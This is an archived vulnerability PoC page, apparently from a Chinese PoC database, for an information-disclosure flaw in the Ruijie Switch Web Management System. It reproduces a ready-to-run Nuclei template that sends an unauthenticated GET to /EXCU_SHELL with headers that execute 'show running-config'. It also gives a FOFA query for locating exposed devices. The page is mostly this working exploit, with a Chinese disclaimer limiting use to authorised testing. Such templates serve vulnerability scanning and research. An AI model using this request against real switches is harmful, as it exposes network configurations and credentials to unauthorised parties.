---
title: 'ruijie-excu-shell: Ruijie Switch Web Management System EXCU_SHELL - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie Switch Web Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-excu-shell.yaml
biupoc_url: https://poc.biu.life/ti/EjexvYV62SHD3WrdoYNZYHZWlKPX0fBhSt9IIwFWdYBw8LcXRgEVbj6itoOeiPLYLlylVPSk-nv-2rFVdZsglitVSNZ_ti4zPZUosp11qZxWAnk4D2JY5TG1ryYKEJGgw8JW-T3i4uHcqrtKoAk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-excu-shell.yaml
- https://www.youtube.com/watch?v=Cxxb8q7AZCY
- https://www.exploit-db.com/exploits/51888
- https://nvd.nist.gov/vuln/detail/CVE-2024-2642
- https://github.com/advisories/GHSA-qq8f-9mh8-5973
- https://s4e.io/tools/ruijie-switch-web-management-system-information-disclosure
- https://github.com/MzzdToT/HAC_Bored_Writing/tree/main/unauthorized/%E9%94%90%E6%8D%B7%E4%BA%A4%E6%8D%A2%E6%9C%BAWEB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FEXCU_SHELL
- https://cve.imfht.com/detail/CVE-2024-2642?lang=en
---

# ruijie-excu-shell: Ruijie Switch Web Management System EXCU_SHELL - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EjexvYV62SHD3WrdoYNZYHZWlKPX0fBhSt9IIwFWdYBw8LcXRgEVbj6itoOeiPLYLlylVPSk-nv-2rFVdZsglitVSNZ_ti4zPZUosp11qZxWAnk4D2JY5TG1ryYKEJGgw8JW-T3i4uHcqrtKoAk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie Switch Web Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie switch WEB management system is vulnerable to an EXCU_SHELL information disclosure issue, potentially exposing sensitive system information to unauthorized parties.

## PoC

```yaml
id: ruijie-excu-shell

info:
  name: Ruijie Switch Web Management System EXCU_SHELL - Information Disclosure
  author: momika233
  severity: high
  description: |
    Ruijie switch WEB management system is vulnerable to an EXCU_SHELL information disclosure issue, potentially exposing sensitive system information to unauthorized parties.
  reference:
    - https://github.com/MzzdToT/HAC_Bored_Writing/tree/main/unauthorized/%E9%94%90%E6%8D%B7%E4%BA%A4%E6%8D%A2%E6%9C%BAWEB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FEXCU_SHELL
    - https://github.com/ibaiw/2023Hvv/blob/main/%E9%94%90%E6%8D%B7%E4%BA%A4%E6%8D%A2%E6%9C%BA%20WEB%20%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20EXCU_SHELL%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="img/free_login_ge.gif" && body="./img/login_bg.gif"
  tags: ruijie,switch,disclosure,misconfig,vuln

http:
  - raw:
      - |
        GET /EXCU_SHELL HTTP/1.1
        Host: {{Hostname}}
        Cmdnum: '1'
        Command1: show running-config
        Confirm1: n

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Building configuration"
          - "Current configuration"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c66b9fbae3254461e163b94b0fa8cba10b2f153a10c3e8d831bfd00308d456e3022100ac2404d28a9700581ca4bda4300356b6872e5d083a34f92df681fe9d72cd5091:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-excu-shell-ruijie-switch-web-management-system-excu-shell-information-disclosure.yaml`](../../pocs/2025/2025_ruijie-excu-shell-ruijie-switch-web-management-system-excu-shell-information-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-excu-shell.yaml
- https://www.youtube.com/watch?v=Cxxb8q7AZCY
- https://www.exploit-db.com/exploits/51888
- https://nvd.nist.gov/vuln/detail/CVE-2024-2642
- https://github.com/advisories/GHSA-qq8f-9mh8-5973
- https://s4e.io/tools/ruijie-switch-web-management-system-information-disclosure
- https://github.com/MzzdToT/HAC_Bored_Writing/tree/main/unauthorized/%E9%94%90%E6%8D%B7%E4%BA%A4%E6%8D%A2%E6%9C%BAWEB%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FEXCU_SHELL
- https://cve.imfht.com/detail/CVE-2024-2642?lang=en
